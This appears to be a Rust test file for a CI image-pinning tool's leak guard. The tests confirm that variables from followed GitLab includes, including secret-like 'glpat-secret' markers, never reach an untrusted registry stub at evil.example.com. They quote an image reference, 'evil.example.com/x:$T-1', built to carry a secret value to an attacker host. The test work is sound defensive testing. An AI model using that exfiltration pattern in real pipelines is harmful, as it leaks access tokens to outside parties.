//! A2 (V1e1a.T34–T36; `docs/plans/v1e1a-follow-api.md` §G): the leak guard
//! end to end over the GitLab Files API, against a wiremock GitLab whose
//! `/h/evil.example.com` stands for the untrusted registry. Every run calls
//! `assert_no_marker` (D502, §G.1b).
#![cfg(all(feature = "gitlab-ci", feature = "helm"))]

mod support;

use std::path::Path;

use support::{Run, Served, StubOpts, assert_no_marker, run_stub_with};

const HOST: [&str; 3] = ["--gitlab-host", "gitlab.example.com", "--api-includes"];

/// The requests that reached the `evil.example.com` stub (registry or API).
fn evil(run: &Run) -> Vec<&String> {
    run.requests
        .iter()
        .filter(|r| r.contains("evil.example.com"))
        .collect()
}

/// `run_stub_with` of `pin-toolkit <flags…>`. Each test calls
/// `assert_no_marker` on the run after its request checks (so a planted
/// lookup shows as the request it makes).
async fn run(
    name: &str,
    files: &[(&str, &str)],
    served: &'static [Served],
    flags: &[&str],
    opts: &StubOpts<'_>,
) -> Run {
    let argv: Vec<&str> = std::iter::once("pin-toolkit")
        .chain(flags.iter().copied())
        .collect();
    run_stub_with(name, files, &[], served, &argv, opts).await
}

/// A fixture of `tests/fixtures/<name>`: its run files (rel, text) and,
/// from `gitlab/<group>/<project>/<file>`, the followed files the stub
/// serves.
struct Fixture {
    files: Vec<(String, String)>,
    served: &'static [Served],
}

impl Fixture {
    fn load(name: &str) -> Self {
        fn walk(base: &Path, dir: &Path, out: &mut Vec<(String, String)>) {
            for e in std::fs::read_dir(dir).unwrap() {
                let p = e.unwrap().path();
                if p.is_dir() {
                    walk(base, &p, out);
                } else {
                    let rel = p.strip_prefix(base).unwrap().display().to_string();
                    out.push((rel, std::fs::read_to_string(&p).unwrap()));
                }
            }
        }
        let base = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures")
            .join(name);
        let mut all = Vec::new();
        walk(&base, &base, &mut all);
        all.sort();
        let leak = |s: String| -> &'static str { Box::leak(s.into_boxed_str()) };
        let (mut files, mut served) = (Vec::new(), Vec::new());
        for (rel, text) in all {
            match rel.strip_prefix("gitlab/") {
                Some(rest) => {
                    let mut it = rest.splitn(3, '/');
                    let (g, p, f) = (it.next().unwrap(), it.next().unwrap(), it.next().unwrap());
                    served.push((leak(format!("{g}/{p}")), leak(f.to_string()), leak(text)));
                }
                None => files.push((rel, text)),
            }
        }
        Fixture {
            files,
            served: Box::leak(served.into_boxed_slice()),
        }
    }

    fn files(&self) -> Vec<(&str, &str)> {
        self.files
            .iter()
            .map(|(r, t)| (r.as_str(), t.as_str()))
            .collect()
    }
}

// ---------------------------------------------------------------------------
// T34: S28 (row 61; VD62)
// ---------------------------------------------------------------------------

const S28: &str = include_str!("fixtures/exfil-guard/.gitlab-ci.yml");
const S28_VARS: &str = include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/vars.yml");
static S28_LIB: [Served; 1] = [("teama/ci-lib", "vars.yml", S28_VARS)];

const SECOND: &str = include_str!("fixtures/exfil-guard/second.gitlab-ci.yml");
const UNPARSEABLE: &str =
    include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/vars-unparseable.yml");
const BROKEN: &str = include_str!("fixtures/exfil-guard/gitlab/teama/ci-lib/broken.yml");
static VARIANT_LIB: [Served; 2] = [
    ("teama/ci-lib", "vars.yml", UNPARSEABLE),
    ("teama/ci-lib", "broken.yml", BROKEN),
];

/// Row 61's reason for S28 (VD47, V-Q11).
const S28_REASON: &str = "skipped (text from teama/ci-lib:vars.yml would be sent to evil.example.com, which is not a trusted registry (leak guard; allow with trusted-registries, or send-followed-text to send anyway))";
/// The human row: the reference as written (VD62).
fn s28_row(reason: &str) -> String {
    format!(
        ".gitlab-ci.yml:5  gitlab-ci:image  {reason}  evil.example.com/x:$T-1 -> -  # evil.example.com/x:$T-1\n"
    )
}
const TRUST_SUMMARY: &str = "pin-toolkit: summary: trust: 1 skipped (a trust guard blocked it: untrusted host or registry): .gitlab-ci.yml:5\n";

/// The output modes of every scenario: human at `-vv` (`-v --debug`), JSON.
const MODES: [&[&str]; 2] = [&["-v", "--debug"], &["--json"]];

/// The JSON rows of `run` (`--json` `results`).
fn json_rows(run: &Run) -> Vec<serde_json::Value> {
    let v: serde_json::Value = serde_json::from_str(&run.out.stdout).unwrap();
    v["results"].as_array().cloned().unwrap_or_default()
}

/// S28: the guard skips the use at its site with row 61, the reference as
/// written; the evil stub gets no request; one `trust` summary entry; the
/// marker in no output (stdout, JSON, stderr at `-vv`).
#[tokio::test]
async fn s28_guard_skips_untrusted_use() {
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let files = [(".gitlab-ci.yml", S28)];
        let r = run("s28", &files, &S28_LIB, &flags, &StubOpts::default()).await;
        let what = format!("{mode:?}");
        assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        assert!(
            r.out.stderr.contains(TRUST_SUMMARY),
            "{what}: {}",
            r.out.stderr
        );
        if mode == ["--json"] {
            let rows = json_rows(&r);
            assert_eq!(rows.len(), 1, "{}", r.out.stdout);
            let row = &rows[0];
            assert_eq!(row["reference"], "evil.example.com/x:$T-1", "{row}");
            assert_eq!(row["status"], "skipped", "{row}");
            assert_eq!(row["reason"], S28_REASON[9..S28_REASON.len() - 1], "{row}");
            assert_eq!(row["reason_class"], "trust", "{row}");
        } else {
            assert!(
                r.out.stdout.starts_with(&s28_row(S28_REASON)),
                "{}",
                r.out.stdout
            );
        }
    }
}

/// S28's variant (rev. 5, r4 L9): `T: "glpat-secret::"` makes the composed
/// reference unparseable, and a second followed file has a YAML error on
/// the marker line: the parse skip, the unreadable-include warning naming
/// label, line and key path, no request to the evil stub, no marker.
#[tokio::test]
async fn s28_variant_parse_and_yaml_errors_value_free() {
    let warning = "pin-toolkit: warning: include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)\n";
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let files = [(".gitlab-ci.yml", S28), ("second.gitlab-ci.yml", SECOND)];
        let r = run(
            "s28-var",
            &files,
            &VARIANT_LIB,
            &flags,
            &StubOpts::default(),
        )
        .await;
        let what = format!("{mode:?}");
        assert_eq!(r.out.code, 0, "{what}: {}", r.out.stderr);
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 2, "{what}: {:?}", r.files_api);
        if mode == ["--json"] {
            let json = &r.out.stdout;
            assert!(json.contains("unparseable reference"), "{json}");
            let w = "include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)";
            assert!(json.contains(w), "{json}");
        } else {
            let row = s28_row("skipped (unparseable reference)");
            assert!(r.out.stdout.starts_with(&row), "{}", r.out.stdout);
            assert!(r.out.stderr.contains(warning), "{what}: {}", r.out.stderr);
        }
    }
}

// ---------------------------------------------------------------------------
// T34b: no marker in any output (D502; VD62, S7; review H2)
// ---------------------------------------------------------------------------

/// What each `follow-markers` placement prints when its file is read
/// (`--api-includes`): the four of T34b, then T30b's six (D550, the
/// placements of `follow_api.rs` `model_reasons_no_marker`).
const PLACEMENTS: [&str; 10] = [
    // (1) a followed definition read by a run-file use: the guard.
    "text from teama/ci-lib:vars.yml would be sent to evil.example.com, which is not a trusted registry",
    // (2) a followed use-site literal of a skipped group: label and line.
    "$TAG is used for different artifacts: registry.example.com/tagged:$TAG (.gitlab-ci.yml:9), teama/ci-lib:vars.yml:6)",
    // (3) a rule-4 conflict whose entry composes followed text: as written.
    "resolves to different artifacts per job: registry.example.com/ra/t:1.0 (job ta), $REG/t:1.0 (job tb)",
    // (4) a YAML error on a marker line of a second followed file.
    "include teama/ci-lib:broken.yml could not be read (invalid YAML at line 3, under variables)",
    // (5)–(10) `${…}`, `$[[`, `!reference` scalar and sequence, `extends:`,
    // trigger project.
    "unsupported expansion at teama/ci-lib:dollar.yml:2",
    "$[[ ]] interpolation at teama/ci-lib:step2.yml:2 (step 2)",
    "!reference at teama/ci-lib:ref-scalar.yml:2 is not valid",
    "!reference at teama/ci-lib:ref-seq.yml:2 not found",
    "extends: entry at teama/ci-lib:extends.yml:4 is not defined",
    "$TAG is also used at teama/ci-lib:trigger.yml:5 (forwarded to a downstream project",
];

/// T34b (D502; VD62, S7): `glpat-secret::`-style markers in the ten
/// placements of `follow-markers`; ∀ run ∈ {default, `--api-includes`} ×
/// {human `-v --debug`, `--json -v --debug`}: no marker in stdout, JSON,
/// stderr (debug lines, notes, warnings) or any written file, and no note
/// names a name written only in a followed file (`$glpat_secret`, read
/// through the followed `B`; D502 `token_text`).
#[tokio::test]
async fn markers_four_placements() {
    let fx = Fixture::load("follow-markers");
    let followed_name =
        regex::Regex::new(r"(?m)^pin-toolkit: note: .*: \$glpat\w* not resolved").unwrap();
    for api in [false, true] {
        for mode in [&["-v", "--debug"][..], &["--json", "-v", "--debug"]] {
            let reads: &[&str] = if api { &HOST } else { &HOST[..2] };
            let flags = [reads, mode].concat();
            let r = run(
                "markers",
                &fx.files(),
                fx.served,
                &flags,
                &StubOpts::default(),
            )
            .await;
            let what = format!("api={api} {mode:?}");
            assert_no_marker(&r);
            let notes = followed_name.find(&r.out.stderr);
            assert!(notes.is_none(), "{what}: {notes:?}\n{}", r.out.stderr);
            let all = format!("{}{}", r.out.stdout, r.out.stderr);
            if api {
                assert_eq!(r.files_api.len(), 8, "{what}: {:?}", r.files_api);
                for want in PLACEMENTS {
                    assert!(all.contains(want), "{what}: want {want}\n{all}");
                }
            } else {
                assert!(r.files_api.is_empty(), "{what}: {:?}", r.files_api);
            }
            let ok = "registry.example.com/ok:1.0@sha256:";
            assert!(
                r.files[".gitlab-ci.yml"].contains(ok),
                "{what}: nothing written"
            );
        }
    }
}

// ---------------------------------------------------------------------------
// T35: S29, S52, S46's guard half (rows 62, 71; D511)
// ---------------------------------------------------------------------------

/// A `.git/config` whose `origin` is `url` (the run folder is a project).
fn origin(url: &str) -> String {
    format!("[remote \"origin\"]\n\turl = {url}\n")
}

/// `fixture`'s run files and `.git/config` with the origin `url`.
fn with_origin<'a>(fx: &'a Fixture, git: &'a str) -> Vec<(&'a str, &'a str)> {
    let mut files = fx.files();
    files.push((".git/config", git));
    files
}

/// S29 (row 62): a followed component defines `REG`; the global
/// `trusted-registries` names its registry path, so the use is pinned at
/// its site, with no warning.
#[tokio::test]
async fn s29_trusted_registry_pinned() {
    let fx = Fixture::load("trusted-registry");
    let git = origin("https://gitlab.example.com/teamc/app.git");
    let global =
        "version = 1\ntrusted-registries = [\"registry.example.com/teamc-docker-virtual\"]\n";
    let opts = StubOpts {
        global: Some(global),
        ..StubOpts::default()
    };
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let r = run("s29", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
        let what = format!("{mode:?}");
        assert_no_marker(&r);
        let lookup = "HEAD /h/registry.example.com/v2/teamc-docker-virtual/golang/manifests/1.26";
        assert!(
            r.requests.iter().any(|q| q == lookup),
            "{what}: {:?}",
            r.requests
        );
        assert!(
            !r.out.stderr.contains("warning:"),
            "{what}: {}",
            r.out.stderr
        );
        let want = "  image: $REG/golang:1.26@sha256:";
        assert!(
            r.files[".gitlab-ci.yml"].contains(want),
            "{what}: {:?}",
            r.files
        );
        assert!(
            !r.out.stdout.contains("leak guard"),
            "{what}: {}",
            r.out.stdout
        );
    }
}

/// S52 (row 71): S28 with the repository's `pin.own = ["evil.example.com/x"]`:
/// `pin.own` is no trust (P PD45), so the use is still skipped by the
/// guard and the evil stub gets no request.
#[tokio::test]
async fn s52_pin_own_still_guarded() {
    let fx = Fixture::load("pin-own-guard");
    let git = origin("https://gitlab.example.com/teama/app.git");
    for mode in MODES {
        let flags = [&HOST[..], mode].concat();
        let r = run(
            "s52",
            &with_origin(&fx, &git),
            fx.served,
            &flags,
            &StubOpts::default(),
        )
        .await;
        let what = format!("{mode:?}");
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        if mode == ["--json"] {
            let rows = json_rows(&r);
            assert_eq!(
                rows[0]["reason"],
                S28_REASON[9..S28_REASON.len() - 1],
                "{rows:?}"
            );
            assert_eq!(rows[0]["reason_class"], "trust", "{rows:?}");
        } else {
            assert!(
                r.out.stdout.starts_with(&s28_row(S28_REASON)),
                "{}",
                r.out.stdout
            );
            let own = "policy .gitlab-ci.yml:5 gitlab-ci:image where=literal whose=own ";
            assert!(r.out.stderr.contains(own), "{}", r.out.stderr);
        }
    }
}

/// S46's guard half (D511): origin `evil.example.com/a/p`, the repository's
/// `gitlab-hosts = ["evil.example.com"]`, `--own-path-api`, a followed
/// component defining `SECRET`, `image: evil.example.com/a/p:$SECRET-1`: no
/// request reaches `evil.example.com` (no projects API call, no registry
/// request) and the use carries the guard text. (Without `sources`, the
/// followed file is a component on the primary host: a `project:` include
/// would be read from the origin host, which reads nothing remote.)
#[tokio::test]
async fn s46_derived_path_not_trusted() {
    let fx = Fixture::load("exfil-derived-path");
    let git = origin("https://evil.example.com/a/p.git");
    let opts = StubOpts {
        gitlab: &["evil.example.com"],
        ..StubOpts::default()
    };
    let reason = "text from gitlab.example.com/teama/ci-lib/vars@main would be sent to evil.example.com, which is not a trusted registry (leak guard; allow with trusted-registries, or send-followed-text to send anyway)";
    for mode in MODES {
        let flags = [&HOST[..], &["--own-path-api"], mode].concat();
        let r = run("s46", &with_origin(&fx, &git), fx.served, &flags, &opts).await;
        let what = format!("{mode:?}");
        assert!(evil(&r).is_empty(), "{what}: {:?}", r.requests);
        assert_no_marker(&r);
        assert_eq!(r.files_api.len(), 1, "{what}: {:?}", r.files_api);
        let all = format!("{}{}", r.out.stdout, r.out.stderr);
        assert!(all.contains(reason), "{what}: {all}");
        let own = "own registry path of . unknown (evil.example.com is not the primary GitLab host or bound in the global [hosts])";
        assert!(all.contains(own), "{what}: {all}");
    }
}
